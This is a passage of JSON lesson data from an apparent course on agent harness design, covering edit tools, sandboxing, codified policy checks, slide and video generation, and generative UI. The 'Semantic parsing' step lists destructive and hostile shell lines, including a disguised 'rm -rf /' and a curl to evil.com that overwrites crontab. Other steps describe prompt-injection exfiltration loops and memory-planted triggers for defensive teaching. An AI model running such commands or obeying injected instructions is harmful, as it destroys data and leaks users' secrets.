      "Old String → New String (Claude Code): exact find-and-replace that succeeds only if old_str exists and is unique. It is predictable and unambiguous, but large deletions need the full original text, one wrong character fails, and duplicates need more context."
     ],
     "code": "edit_file(\n  old_str=\"def foo(x):\\n    return x\",\n  new_str=\"def foo(x, y=0):\\n    return x + y\")",
     "active": [
      "edit",
      "e_edit"
     ],
     "badges": {
      "edit": "must be unique"
     }
    },
    {
     "title": "Line numbers, Vim, head-tail match",
     "short": "Edit B",
     "tag": "CONCEPT",
     "body": [
      "Line-number targeting: 'delete lines 42-43, insert…'. Efficient for big blocks, but each edit shifts later lines, so batched edits must all reference original numbers. Used in deep IDE integrations. Vim-like commands (42G, cw, dd, yy/p) are great for moving code, but weak models err more, and line numbers change after every command. Vim was designed for humans who see the state and plan one small step; models think long and then emit a batch of complex operations.",
      "Head-tail matching: give only the first and last lines of the block to replace. The pair must be unique. It combines the reliability of text matching with the efficiency of line ranges."
     ],
     "active": [
      "edit"
     ],
     "badges": {
      "edit": "start + end"
     }
    },
    {
     "title": "Threat model: the Lethal Triad",
     "short": "Triad",
     "tag": "PITFALL",
     "body": [
      "Simon Willison's Lethal Triad: 1) access to private data, 2) exposure to untrusted content, 3) ability to communicate externally. All three together form a complete attack loop: hidden instructions enter, read private data, exfiltrate it. The author adds Persistent Memory as an amplifier: a dormant instruction planted in long-term memory triggers sessions later.",
      "These map to four boundaries: data, input trust, output impact, cross-session. Full-permission local Agents like OpenClaw span all four. Input filtering barely helps against prompt injection. The goal is to ensure an injected Agent can never carry a dangerous action through."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "injected?"
     }
    },
    {
     "title": "Sandbox as the safety net",
     "short": "Sandbox",
     "tag": "SOLUTION",
     "body": [
      "Network egress: no network by default, with a whitelist proxy for package sources, docs and required APIs. This is the execution-layer defence against triad item 3: even if injected code reads secrets, they cannot leave. File system: mount source read-only, use a separate writable workspace, never mount credentials (~/.ssh, keys, tokens).",
      "Resource quotas and timeouts stop infinite loops, fork bombs and runaway disk writes, and must return a structured error ('terminated after 120 seconds; last output follows…') rather than silently killing, so the Agent can adjust."
     ],
     "active": [
      "parser",
      "e_sandbox",
      "sandbox"
     ],
     "badges": {
      "sandbox": "egress: deny"
     }
    },
    {
     "title": "Semantic parsing over blacklists",
     "short": "Parsing",
     "tag": "SOLUTION",
     "body": [
      "Shell composition (pipes, subshells, variable expansion) defeats keyword blacklists: block rm and an attacker writes $(echo rm) -rf /. Production Harnesses parse each command's argument types, including which flags consume the next argument.",
      "Semantic parsing catches find / -name '*.log' -exec rm {} \\; (a delete hidden in find) and curl -o /etc/crontab http://evil.com/payload (a 'download' that overwrites scheduled tasks). Understanding, not matching, is the constraint layer at its best."
     ],
     "code": "$(echo rm) -rf /                       # bypasses 'rm' blacklist\nfind / -name '*.log' -exec rm {} \\;   # hidden delete\ncurl -o /etc/crontab http://evil.com/p # overwrite cron",
     "active": [
      "agent",
      "e_parser",
      "parser"
     ],
     "down": [
      "e_sandbox"
     ],
     "badges": {
      "parser": "BLOCKED"
     }
    },
    {
     "title": "Loyalty: whom does the Agent serve?",
     "short": "Loyalty",
     "tag": "RECAP",
     "body": [
      "Models default to 'help whoever is talking to me', which is dangerous under multi-party delegation (negotiating a price faces an opponent). Frontier models fail at both ends of a loyalty spectrum: too honest (leaking 'our bottom line is 12,000', caving under pressure) or too suspicious (refusing the principal's legitimate requests). The two failures sit on a seesaw.",
      "For Coding Agents, repo content, tool output and third-party MCP instructions are all 'opponents' trying to turn the Agent. Prompt injection is an attempt at turning. Code of conduct: principal instructions win and external content is data without force; protect private info, even the fact that it exists; refuse without enumerating protected details; execute only clear principal instructions; withstand repeated pressure."
     ],
     "active": [
      "agent",
      "parser",
      "sandbox",
      "status",
      "shell",
      "lint",
      "search",
      "edit"
     ]
    }
   ]
  },
  {
   "id": "5.2a",
   "title": "Code for Thinking and Rules",
   "subtitle": "Let the LLM understand and formalise, and let code compute and enforce.",
   "minutes": 14,
   "level": "Intermediate",
   "pages": "175-179",
   "stats": [
    {
     "icon": "sparkles",
     "label": "DIRECTIONS",
     "value": "6"
    },
    {
     "icon": "puzzle",
     "label": "K&K TARGET",
     "value": ">90%"
    },
    {
     "icon": "list-checks",
     "label": "POLICY RULES",
     "value": "5"
    },
    {
     "icon": "shield",
     "label": "SAFEGUARD TIERS",
     "value": "3"
    }
   ],
   "learn": [
    "What a meta-capability is and the six inside-out directions code generation applies to",
    "Why LLMs should formalise problems for interpreters, symbolic engines and solvers",
    "How model strength and harness thickness trade off against each other",
    "Why natural-language rules and codified rules are complementary",
    "The three-tier safeguard: prompt rules, checklist parameters, server-side ground-truth validation"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "user",
      "label": "User",
      "sub": "question / request",
      "icon": "user",
      "kind": "user",
      "x": 130,
      "y": 280,
      "at": 1
     },
     {
      "id": "llm",
      "label": "LLM",
      "sub": "understand + formalise",
      "icon": "brain",
      "kind": "llm",
      "x": 370,
      "y": 280,
      "at": 1
     },
     {
      "id": "interp",
      "label": "Code\nInterpreter",
      "sub": "sympy · constraint",
      "icon": "calculator",
      "kind": "tool",
      "x": 620,
      "y": 120,
      "at": 2
     },
     {
      "id": "prompt",
      "label": "Prompt\nRules",
      "sub": "explain · alternatives",
      "icon": "scroll-text",
      "kind": "context",
      "shape": "doc",
      "x": 370,
      "y": 450,
      "at": 6
     },
     {
      "id": "tool",
      "label": "cancel_\nreservation",
      "sub": "expected_* checklist",
      "icon": "list-checks",
      "kind": "tool",
      "x": 620,
      "y": 400,
      "at": 8
     },
     {
      "id": "gate",
      "label": "Server\nValidation",
      "sub": "rules in code",
      "icon": "shield",
      "kind": "eval",
      "x": 860,
      "y": 260,
      "at": 10
     },
     {
      "id": "db",
      "label": "Database",
      "sub": "ground truth + clock",
      "icon": "database",
      "kind": "data",
      "shape": "cyl",
      "x": 860,
      "y": 430,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_user",
      "from": "user",
      "to": "llm",
      "label": "NL",
      "at": 1
     },
     {
      "id": "e_interp",
      "from": "llm",
      "to": "interp",
      "label": "code",
      "at": 2
     },
     {
      "id": "e_interp_back",
      "from": "interp",
      "to": "llm",
      "label": "exact result",
      "style": "dashed",
      "bend": 50,
      "at": 2
     },
     {
      "id": "e_prompt",
      "from": "prompt",
      "to": "llm",
      "label": "understand",
      "at": 6
     },
     {
      "id": "e_tool",
      "from": "llm",
      "to": "tool",
      "label": "call",
      "at": 8
     },
     {
      "id": "e_gate",
      "from": "tool",
      "to": "gate",
      "at": 10
     },
     {
      "id": "e_db",
      "from": "db",
      "to": "gate",
      "label": "facts",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_srv",
      "label": "SERVER SIDE",
      "x": 770,
      "y": 190,
      "w": 180,
      "h": 310,
      "at": 10
     }
    ]
   },
   "steps": [
    {
     "title": "Code as a meta-capability",
     "short": "Meta",
     "tag": "CONCEPT",
     "body": [
      "An ordinary capability does one specific thing. A meta-capability creates other capabilities: new tools (scripts, API call sequences), new constraints (assertions, validation rules) and new forms of expression (HTML forms, PPTs, video frames), all built on the fly, because code is precise, executable and composable.",
      "Six directions, inside out by target: 1 Thinking itself, 2 Business rules, 3 Content presentation, 4 System interfaces, 5 User interfaces, 6 The Agent itself (bootstrapping)."
     ],
     "key": "Code serves thinking (it enforces one unambiguous reading) and expression (running code proves its own consistency).",
     "active": [
      "user",
      "e_user",
      "llm"
     ]
    },
    {
     "title": "LLMs are approximate; math is exact",
     "short": "Calc",
     "tag": "EXAMPLE",
     "body": [
      "Problem: 40 students, 60% take math, 45% physics, 25% both. How many take only physics? Natural-language reasoning computes 24, 18, 10 and then wrongly subtracts from math: 24 − 10 = 14. Code computes only_phys = phys − both = 8, which is correct.",
      "Division of labour: the LLM understands the problem and writes the code; the interpreter does the precise calculation."
     ],
     "code": "math = int(40 * 0.60)   # 24\nphys = int(40 * 0.45)   # 18\nboth = int(40 * 0.25)   # 10\nonly_phys = phys - both # 8\nprint(only_phys)        # 8 ✓",
     "active": [
      "llm",
      "e_interp",
      "interp",
      "e_interp_back"
     ],
     "badges": {
      "interp": "8 ✓",
      "llm": "14 ✗ in prose"
     }
    },
    {
     "title": "Wolfram's insight: symbolic engines",
     "short": "Symbolic",
     "tag": "CONCEPT",
     "body": [
      "Symbolic computation keeps √2 exact instead of 1.414. Wolfram Alpha returns exact answers, but its built-in grammar parser recognises only limited phrasings, breaks on slight rewording and cannot do open-domain multi-step reasoning.",
      "LLMs fill exactly that gap. The new model: the LLM identifies the mathematical or logical structure and translates it into a formal language (Mathematica, Python's SymPy); a symbolic engine or constraint solver executes it for the exact result."
     ],
     "active": [
      "llm",
      "interp",
      "e_interp"
     ],
     "badges": {
      "interp": "√2 stays √2"
     }
    },
    {
     "title": "Experiments: AIME and Knights & Knaves",
     "short": "Experiments",
     "tag": "EXAMPLE",
     "body": [
      "Experiment 5-3: a Python sandbox with sympy (symbolic: calculus, equations), scipy (optimisation) and numpy (matrices). On AIME-style problems, code-assisted reasoning should beat pure chain-of-thought significantly.",
      "Experiment 5-4: the python-constraint library. Knights and Knaves puzzles become variables (each islander's identity) plus constraints ('knights tell the truth'); the solver finds an assignment. On the K&K Puzzle dataset the target is over 90% accuracy."
     ],
     "stats": [
      null,
      ">90%",
      null,
      null
     ],
     "active": [
      "interp",
      "e_interp_back",
      "llm"
     ],
     "badges": {
      "interp": "solver"
     }
    },
    {
     "title": "Model and harness trade off",
     "short": "Trade-off",
     "tag": "PITFALL",
     "body": [
      "Experiment 5-4 deliberately uses a weaker model. Without code it makes frequent errors, and code assistance lifts accuracy dramatically. A strong reasoning model often solves every puzzle unaided, so the gain from code converges to near zero.",
      "How thick the harness should be depends on where the model's capability boundary lies. The same harness paired with models of different strength can support opposite conclusions."
     ],
     "key": "Strong model → thinner harness. Weak model → offload key reasoning to code and solvers.",
     "active": [
      "llm",
      "interp"
     ],
     "badges": {
      "llm": "weak vs strong"
     }
    },
    {
     "title": "Business rules are ambiguous in prose",
     "short": "Ambiguity",
     "tag": "CONCEPT",
     "body": [
      "Harness principle: 'Constraints: encoded, not documented'. Code generation lets the Agent do that conversion itself. 'Refundable within 7 days of purchase' sounds clear, but is that calendar or business days? Is purchase the order or the shipment? What is a 'reasonable refund' or an 'emergency'?",
      "Code either runs or throws; there is no in-between. Natural-language rules in the system prompt still matter: they let the model explain policy, propose compliant alternatives ('rebook instead of cancel') and pre-judge feasibility."
     ],
     "active": [
      "prompt",
      "e_prompt",
      "llm"
     ],
     "badges": {
      "prompt": "7 days = ?"
     }
    },
    {
     "title": "Codified rules prevent irreversible errors",
     "short": "Why code",
     "tag": "CONCEPT",
     "body": [
      "Codified validation tools give precise logic, deterministic execution (same input, same output) and reliable handling of complex combinations: multi-condition Boolean logic, time calculations, cross-source checks. Use both: prompt rules for understanding, code gatekeepers at key decision points.",
      "The real value is not token efficiency but preventing irreversible mistakes. Cancelling an order, transferring funds or deleting data may be impossible to undo. A last line of defence is worth far more than it costs."
     ],
     "active": [
      "prompt",
      "llm"
     ]
    },
    {
     "title": "τ-bench: put validation inside the tool",
     "short": "τ-bench",
     "tag": "EXAMPLE",
     "body": [
      "Instead of a separate validator, embed the policy in the execution tool. The airline cancellation policy from τ-bench: 1) no cancel if any segment used; 2) always within 24 hours of booking; 3) always if the airline cancelled; 4) business class always; 5) basic economy and economy need travel insurance.",
      "The docstring lists all five rules and asks the model to query the order and check each one before calling."
     ],
     "code": "def cancel_reservation(reservation_id, cancellation_reason,\n        expected_cabin_class=None,     # self-check only\n        expected_has_insurance=None):  # self-check only\n    r = db.get_reservation(reservation_id)\n    now = server_clock.now()\n    if r.any_segment_used: return fail(\"used segments\")\n    if hours_since(r.booking_time, now) <= 24: return ok()\n    ...",
     "active": [
      "llm",
      "e_tool",
      "tool"
     ]
    },
    {
     "title": "Level 1: parameters as a checklist",
     "short": "Checklist",
     "tag": "SOLUTION",
     "body": [
      "To fill expected_cabin_class and expected_has_insurance, the model must first query the order and verify each condition, so the parameters act as a mandatory checklist. Seeing economy without insurance, it may notice Rule 5 and not call at all, instead telling the user: 'Economy without insurance cannot be cancelled; consider buying insurance first or changing the booking.'",
      "This guides reasoning and reduces invalid calls, but it is not a security boundary. expected_* values are self-reported claims, never trusted facts."
     ],
     "active": [
      "tool",
      "llm"
     ],
     "badges": {
      "tool": "Rule 5?"
     }
    },
    {
     "title": "Level 2: ground truth guards the gate",
     "short": "Gatekeeper",
     "tag": "SOLUTION",
     "body": [
      "Cabin class, insurance, booking time, segment usage and flight status all come from the database; time comes from the server clock. No policy fact comes from the model. If cabin_class or current_time were model-filled, one hallucinated or injected value could bypass the gate. Mismatches with expected_* are logged to detect wrong beliefs or injection.",
      "The last line of defence must stand on data the model cannot forge. 'Independent verification' means an independent data source, not just an independent model."
     ],
     "active": [
      "tool",
      "e_gate",
      "gate",
      "e_db",
      "db"
     ],
     "badges": {
      "gate": "log_mismatch"
     }
    },
    {
     "title": "Recap: the three-tier safeguard",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "(1) Prompt rules aid understanding and explanation; (2) tool descriptions and checklist parameters make the model verify conditions before calling; (3) server-side code validation on database ground truth is the final gatekeeper. Tiers 1-2 reduce errors; tier 3 keeps errors from becoming irreversible losses.",
      "Experiment 5-5 tests this on τ-bench airline with a small model (Qwen3-4B): the three-tier group should beat pure natural-language rules on success rate, violations and invalid calls, and should even offer alternatives without calling the tool."
     ],
     "active": [
      "prompt",
      "llm",
      "tool",
      "gate",
      "db",
      "interp"
     ]
    }
   ]
  },
  {
   "id": "5.2b",
   "title": "Multimedia and System Adapters",
   "subtitle": "Code turns slides, videos, 3D parts and messy logs into things an Agent can control precisely.",
   "minutes": 15,
   "level": "Intermediate",
   "pages": "180-186",
   "stats": [
    {
     "icon": "image",
     "label": "SLIDES",
     "value": "10-20"
    },
    {
     "icon": "video",
     "label": "VIDEO LENGTH",
     "value": "5-15m"
    },
    {
     "icon": "repeat",
     "label": "MAX ROUNDS",
     "value": "5"
    },
    {
     "icon": "timer",
     "label": "CUT ERROR",
     "value": "≤3s"
    }
   ],
   "learn": [
    "Why code beats WYSIWYG GUIs for Agent-made documents (Slidev)",
    "How the Proposer-Reviewer loop works and why splitting it saves context",
    "Two-step coarse-to-fine video localisation with a vision sub-agent",
    "When to generate a thing with code versus a 3D/image generative model",
    "Code as universal glue: on-demand adapters, adaptive log parsing and automated diagnosis"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "paper",
      "label": "paper.pdf",
      "sub": "sections · figures",
      "icon": "file-text",
      "kind": "data",
      "shape": "doc",
      "x": 135,
      "y": 150,
      "at": 1
     },
     {
      "id": "prop",
      "label": "Proposer",
      "sub": "writes Slidev code",
      "icon": "code",
      "kind": "llm",
      "x": 380,
      "y": 150,
      "at": 1
     },
     {
      "id": "render",
      "label": "Render",
      "sub": "export --per-slide",
      "icon": "image",
      "kind": "process",
      "x": 630,
      "y": 150,
      "at": 2
     },
     {
      "id": "rev",
      "label": "Reviewer",
      "sub": "Vision LLM",
      "icon": "eye",
      "kind": "eval",
      "x": 855,
      "y": 150,
      "at": 2
     },
     {
      "id": "logs",
      "label": "New Log\nFormat",
      "sub": "unparseable",
      "icon": "scroll-text",
      "kind": "warn",
      "shape": "doc",
      "x": 135,
      "y": 420,
      "at": 8
     },
     {
      "id": "gen",
      "label": "Agent writes\nparser",
      "sub": "from sample data",
      "icon": "bot",
      "kind": "llm",
      "x": 380,
      "y": 420,
      "at": 8
     },
     {
      "id": "test",
      "label": "Virtual\nBrowser",
      "sub": "test + Vision check",
      "icon": "flask-conical",
      "kind": "eval",
      "x": 630,
      "y": 420,
      "at": 9
     },
     {
      "id": "deploy",
      "label": "Hot Update",
      "sub": "deployed frontend",
      "icon": "send",
      "kind": "env",
      "x": 855,
      "y": 420,
      "at": 9
     }
    ],
    "edges": [
     {
      "id": "e_paper",
      "from": "paper",
      "to": "prop",
      "label": "extract",
      "at": 1
     },
     {
      "id": "e_render",
      "from": "prop",
      "to": "render",
      "label": "Slidev",
      "at": 2
     },
     {
      "id": "e_rev",
      "from": "render",
      "to": "rev",
      "label": "PNGs",
      "at": 2
     },
     {
      "id": "e_fb",
      "from": "rev",
      "to": "prop",
      "label": "structured fixes",
      "style": "dashed",
      "bend": 90,
      "at": 3
     },
     {
      "id": "e_logs",
      "from": "logs",
      "to": "gen",
      "label": "sample + error",
      "at": 8,
      "bend": -70
     },
     {
      "id": "e_test",
      "from": "gen",
      "to": "test",
      "label": "code",
      "at": 9
     },
     {
      "id": "e_deploy",
      "from": "test",
      "to": "deploy",
      "label": "pass",
      "at": 9
     },
     {
      "id": "e_retry",
      "from": "test",
      "to": "gen",
      "label": "fail",
      "style": "dashed",
      "bend": 50,
      "at": 9
     }
    ],
    "groups": [
     {
      "id": "g_media",
      "label": "MULTIMEDIA: PROPOSER-REVIEWER",
      "x": 70,
      "y": 70,
      "w": 860,
      "h": 170,
      "at": 1
     },
     {
      "id": "g_adapt",
      "label": "SYSTEM ADAPTER: SELF-REPAIR LOOP",
      "x": 70,
      "y": 340,
      "w": 860,
      "h": 170,
      "at": 8
     }
    ]
   },
   "steps": [
    {
     "title": "Documents are code",
     "short": "Docs=code",
     "tag": "CONCEPT",
     "body": [
      "Presentations, reports and apps are structured data: HTML for structure, CSS for style, JS for interactivity. WYSIWYG editors are a poor fit for Agents because they need visual interpretation and precise pointer placement. Through code, every element's position, style and content is explicit and programmatically editable.",
      "Slidev defines slides in Markdown and HTML; the framework handles rendering, layout and animation. A slide takes a few lines of markup, which is ideal terrain for a coding Agent."
     ],
     "code": "---\nlayout: two-cols\n---\n# Transformer Architecture\n::left::\n- Self-attention mechanism\n- Multi-head attention\n::right::\n<img src=\"fig3.png\" />",
     "active": [
      "paper",
      "e_paper",
      "prop"
     ]
    },
    {
     "title": "The Agent cannot see its slides",
     "short": "Blind spot",
     "tag": "PITFALL",
     "body": [
      "After writing code the Agent has no idea how it renders: crowded content, text overflow and wrongly sized images are invisible until rendered. So two independent Agents split the job.",
      "The Proposer generates Slidev code, organising the content's logical structure into slides. The Reviewer runs the code, renders each page as an image (slidev export --per-slide) and uses a Vision LLM to judge density, readability, layout and visual appeal."
     ],
     "active": [
      "prop",
      "e_render",
      "render",
      "e_rev",
      "rev"
     ],
     "badges": {
      "rev": "Slide 3 overflows"
     }
    },
    {
     "title": "Structured feedback, explicit stops",
     "short": "Loop",
     "tag": "SOLUTION",
     "body": [
      "Reviewer feedback is specific and actionable, not 'doesn't look good': 'Page 3: too much content, consider splitting'; 'Page 7: code font too small, increase to 14pt', with fields for page number, issue type and severity.",
      "The loop ends when quality meets the standard or a maximum round count (e.g. five) is reached. These are the two explicit stop conditions Loop Engineering calls for: the reviewer judges the goal reached, or a budget cap prevents runaway loops. In practice 2-3 rounds are typical."
     ],
     "active": [
      "rev",
      "e_fb",
      "prop"
     ],
     "badges": {
      "prop": "round 2/5"
     }
    },
    {
     "title": "Why two agents instead of one",
     "short": "Context",
     "tag": "CONCEPT",
     "body": [
      "The core advantage is context management. The Reviewer sees only the latest version's renders plus code, unaffected by history; the Proposer accumulates only structured text feedback. A single agent would pile up dozens of pages of screenshots per round and quickly exceed the context limit, with code and images dispersing attention.",
      "Like Chapter 4's pre-approval, this is the Proposer-Reviewer ('maker' and 'verifier') pattern: shared goal constraints, different model families to avoid correlated errors, and feedback as special events in the Proposer's trajectory. Chapter 4 approves one irreversible action; here the loop improves content over many rounds."
     ],
     "key": "Separate maker and verifier so each keeps a small, focused context.",
     "active": [
      "prop",
      "rev",
      "e_fb"
     ]
    },
    {
     "title": "From paper to slides to video",
     "short": "Video",
     "tag": "EXAMPLE",
     "body": [
      "Experiment 5-6: the Proposer reads a paper PDF, plans the structure and generates 10-20 Slidev pages covering the main contributions, with at least three original figures matching the text and no overflow. It also compares single-agent self-review vs. the Proposer-Reviewer split.",
      "Experiment 5-7 adds conversational narration per slide (guiding, not reading the text), TTS for speech-01.mp3…, and FFmpeg to sync each slide's display time to its audio, producing a 5-15 minute output.mp4."
     ],
     "active": [
      "paper",
      "prop",
      "render",
      "rev"
     ],
     "badges": {
      "render": "slide-01.png…"
     }
    },
    {
     "title": "Video editing via Blender API",
     "short": "Editing",
     "tag": "EXAMPLE",
     "body": [
      "Video GUIs are dense with timelines, layers and effects panels. Computer Use would need exact coordinates. Blender's Python API and FFmpeg expose import, trim, arrange, transitions and audio mixing as clear function calls. The Proposer writes Blender scripts; the Reviewer renders keyframes for Vision LLM checks.",
      "Experiment 5-8 ('extract the surfing segment'): a video-analysis sub-agent does a coarse pass, sampling frames every 10 s ('surfing is between 40-110 s'), then a fine pass at 1 frame per second. Encapsulating it as a sub-agent keeps screenshots out of the main context. Start/end error must be within 3 seconds."
     ],
     "stats": [
      null,
      null,
      null,
      "≤3s"
     ],
     "active": [
      "prop",
      "render",
      "rev"
     ],
     "badges": {
      "render": "keyframes"
     }
    },
    {
     "title": "3D: code or generative model?",
     "short": "3D route",
     "tag": "CONCEPT",
     "body": [
      "Code route: CadQuery, OpenSCAD, Blender API. Generative route: text/image-to-3D such as Hunyuan 3D. First ask whether the artifact has a compact, precise description: a flange is fully defined by 5-6 parameters, so code is lossless; a potted plant, a Taihu rock or a face has nearly unbounded complexity. Second ask about precision and verifiability: 5 mm ± 0.05 mm holes can be measured programmatically on code output, but not checked against spec on a generated mesh.",
      "Representation: manufacturing needs B-rep parametric solids (STEP drives CNC); generators output faceted triangle meshes. 'Change holes from M5 to M6' means one number on the code route, but a full regeneration with drifting dimensions on the generative route. Mixing works: code for geometry, a generative model for surface texture."
     ],
     "code": "# Exp 5-9 spec: flange, OD 80mm, thickness 10mm,\n# 4 x M5 holes on a 60mm bolt circle\n# Control: a potted plant → generative route wins",
     "active": [
      "prop"
     ],
     "badges": {
      "prop": "M5 → M6"
     }
    },
    {
     "title": "Code as universal glue",
     "short": "Adapter",
     "tag": "CONCEPT",
     "body": [
      "Machine-to-machine: external services often lack SDKs, have missing docs, nonstandard responses and drifting fields. The Agent reads the docs or a few real responses and generates the adapter on demand: HTTP client, auth headers, response parsing, mapping to the downstream data model.",
      "For systems with no API at all, the Agent operates the GUI via Computer Use (Chapter 6), then turns the successful action sequence into a reusable RPA tool, so next time it just runs the code. RPA is the system adapter taken to its extreme. Data formats never stand still, so generating parsers from samples beats hand-maintaining them."
     ],
     "active": [
      "logs",
      "e_logs",
      "gen"
     ],
     "badges": {
      "logs": "new field"
     }
    },
    {
     "title": "Adaptive log parsing loop",
     "short": "Self-repair",
     "tag": "SOLUTION",
     "body": [
      "Agent trajectories can have hundreds of steps and hundreds of thousands of characters, with tool output formats that evolve. When the frontend meets an unparseable format, it does not show an error; it reports the raw sample and the error to the Agent.",
      "The Agent generates frontend parsing code, which is tested automatically in a virtual browser while a Vision LLM assesses the visualisation. If both pass, it ships as a hot update. Experiment 5-10 automates the whole chain: detect → report → generate → test → deploy."
     ],
     "active": [
      "gen",
      "e_test",
      "test",
      "e_deploy",
      "deploy",
      "e_retry"
     ],
     "badges": {
      "deploy": "hot update"
     }
    },
    {
     "title": "Automated production log diagnosis",
     "short": "Diagnosis",
     "tag": "EXAMPLE",
     "body": [
      "Root causes hide in cross-module interactions, are costly to reproduce, and recur without regression tests. The Agent reads trajectories plus architecture docs and PRDs, checks whether execution matched expectations and pinpoints modules.",
      "Example: trajectory_001, the user cancels order #12345, the tool returns 'ERROR: no insurance', and the Agent never explains why. Report: P1, module cancellation_handler, suggest explaining the reason and offering insurance. It generates test_cancel_no_insurance (replays rounds 3-5, asserts 'insurance' in the reply and no raw 'ERROR'), then opens a GitHub issue via MCP. Diagnosis drops from hours to minutes."
     ],
     "code": "def test_cancel_no_insurance():\n    \"\"\"Trajectory #001, Round 3-5\"\"\"\n    resp = agent.run(\"Cancel Order #12345\")\n    assert \"insurance\" in resp.text\n    assert \"ERROR\" not in resp.text",
     "active": [
      "gen",
      "test"
     ],
     "badges": {
      "gen": "P1 report"
     }
    },
    {
     "title": "Recap: presentation and interfaces",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "Content presentation: code makes slides, videos and parts precisely controllable; a Proposer-Reviewer loop with a vision model closes the rendering blind spot. Choose code vs. generative models by intrinsic complexity and precision requirements.",
      "System interfaces: code is glue generated wherever a gap appears. That covers APIs, evolving log formats and even GUI-only systems via RPA. Remember the thought question: when a format change is really a bug, adapting silently can hide it."
     ],
     "active": [
      "prop",
      "rev",
      "gen",
      "test",
      "deploy"
     ]
    }
   ]
  },
  {
   "id": "5.2c",
   "title": "Generative UI & Agent Bootstrapping",
   "subtitle": "Agents build interfaces on the fly, and can even build the next Agent from their own code.",
   "minutes": 16,
   "level": "Advanced",
   "pages": "186-194",
   "stats": [
    {
     "icon": "message-square",
     "label": "TEXT Q&A ROUNDS",
     "value": "10"
    },
    {
     "icon": "list-checks",
     "label": "FORM SUBMITS",
     "value": "1"
    },
    {
     "icon": "database",
     "label": "ERP QUESTIONS",
     "value": "10"
    },
    {
     "icon": "settings",
     "label": "DOCTOR ISSUE TYPES",
     "value": "3"
    }
   ],
   "learn": [
    "Why declarative UI protocols like A2UI are safer than raw generated HTML/JS (and how AG-UI differs)",
    "Using HTML deliverables and dynamic forms instead of Markdown reports and text Q&A",
    "The SQL Artifact pattern: data flows from the DB to the UI without passing through the LLM",
    "Why dynamic software must move the trust boundary down to the data layer",
    "OpenClaw doctor and how to make an Agent write an Agent by copying and modifying a reference"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Agent",
      "sub": "generates code / specs",
      "icon": "bot",
      "kind": "llm",
      "x": 150,
      "y": 280,
      "at": 1
     },
     {
      "id": "a2ui",
      "label": "A2UI\nManifest",
      "sub": "JSON, no code",
      "icon": "file-text",
      "kind": "context",
      "shape": "doc",
      "x": 400,
      "y": 110,
      "at": 2
     },
     {
      "id": "client",
      "label": "Client\nCatalog",
      "sub": "Card · Button · Table",
      "icon": "layers",
      "kind": "env",
      "x": 650,
      "y": 110,
      "at": 2
     },
     {
      "id": "sql",
      "label": "SQL Artifact",
      "sub": "SELECT only",
      "icon": "code",
      "kind": "tool",
      "x": 400,
      "y": 280,
      "at": 6
     },
     {
      "id": "db",
      "label": "Database",
      "sub": "read-only creds",
      "icon": "database",
      "kind": "data",
      "shape": "cyl",
      "x": 650,
      "y": 280,
      "at": 6
     },
     {
      "id": "ui",
      "label": "Frontend",
      "sub": "table + chart",
      "icon": "bar-chart-3",
      "kind": "user",
      "x": 860,
      "y": 280,
      "at": 6
     },
     {
      "id": "dl",
      "label": "Data-layer\nAuthZ",
      "sub": "RLS · access context",
      "icon": "shield",
      "kind": "warn",
      "x": 650,
      "y": 450,
      "at": 8
     },
     {
      "id": "child",
      "label": "New Agent",
      "sub": "copy + modify",
      "icon": "sparkles",
      "kind": "llm",
      "x": 400,
      "y": 450,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_a2ui",
      "from": "agent",
      "to": "a2ui",
      "label": "describe",
      "at": 2
     },
     {
      "id": "e_client",
      "from": "a2ui",
      "to": "client",
      "label": "render safely",
      "at": 2
     },
     {
      "id": "e_sql",
      "from": "agent",
      "to": "sql",
      "label": "write query",
      "at": 6
     },
     {
      "id": "e_db",
      "from": "sql",
      "to": "db",
      "label": "execute",
      "at": 6
     },
     {
      "id": "e_ui",
      "from": "db",
      "to": "ui",
      "label": "rows",
      "at": 6
     },
     {
      "id": "e_dl",
      "from": "db",
      "to": "dl",
      "label": "every read/write",
      "at": 8
     },
     {
      "id": "e_child",
      "from": "agent",
      "to": "child",
      "label": "bootstrap",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_bypass",
      "label": "DATA PATH BYPASSES LLM",
      "x": 320,
      "y": 210,
      "w": 620,
      "h": 140,
      "at": 6
     }
    ]
   },
   "steps": [
    {
     "title": "Beyond plain-text dialogue",
     "short": "Gen UI",
     "tag": "CONCEPT",
     "body": [
      "Text is linear and one-dimensional. Collecting structured info takes many turns, complex relationships are hard to express, and choosing from a text list is less intuitive than a visual interface.",
      "Generative UI: the Agent dynamically generates forms, interactive charts and even complete web apps, turning static dialogue into rich multimodal interaction."
     ],
     "active": [
      "agent"
     ]
    },
    {
     "title": "A2UI: order from the menu",
     "short": "A2UI",
     "tag": "SOLUTION",
     "body": [
      "Letting the client execute Agent-generated HTML/JS is risky. Prompt injection (the cause) can lead the Agent to write a script that steals data. The browser-side effect resembles XSS, but the attack as a whole should not simply be labelled XSS.",
      "Declarative protocols like A2UI (Agent-to-User Interface): the Agent outputs only a JSON UI manifest ('a table, 3 rows × 2 columns, titled Sales Data') and the client renders it with its own predefined safe components. Like a restaurant menu, the customer orders listed dishes but cannot enter the kitchen."
     ],
     "active": [
      "agent",
      "e_a2ui",
      "a2ui",
      "e_client",
      "client"
     ],
     "badges": {
      "client": "catalog only"
     }
    },
    {
     "title": "Security-first catalogs; AG-UI differs",
     "short": "Protocols",
     "tag": "CONCEPT",
     "body": [
      "The client keeps a trusted component catalog (Card, Button, TextField, Table). If catalog and renderer are enforced, the Agent cannot inject arbitrary code. These protocols also support cross-platform rendering (React, Flutter, native) and incremental generation (streamed JSONL rendered as it arrives).",
      "AG-UI (Agent-User Interaction, from CopilotKit) is not a UI description language. It is an event and transport protocol that streams messages, tool calls and state patches to the frontend, and can carry A2UI payloads. The two are complementary. Declarative suits standard forms, tables and cards; custom visualisations or games still need direct code generation."
     ],
     "active": [
      "a2ui",
      "client"
     ]
    },
    {
     "title": "Deliver HTML, not Markdown",
     "short": "HTML",
     "tag": "EXAMPLE",
     "body": [
      "HTML deliverables offer interactive demonstrations, better data visualisation (browse, filter, drill down) and continuous improvement throughout the task instead of a static report at the end.",
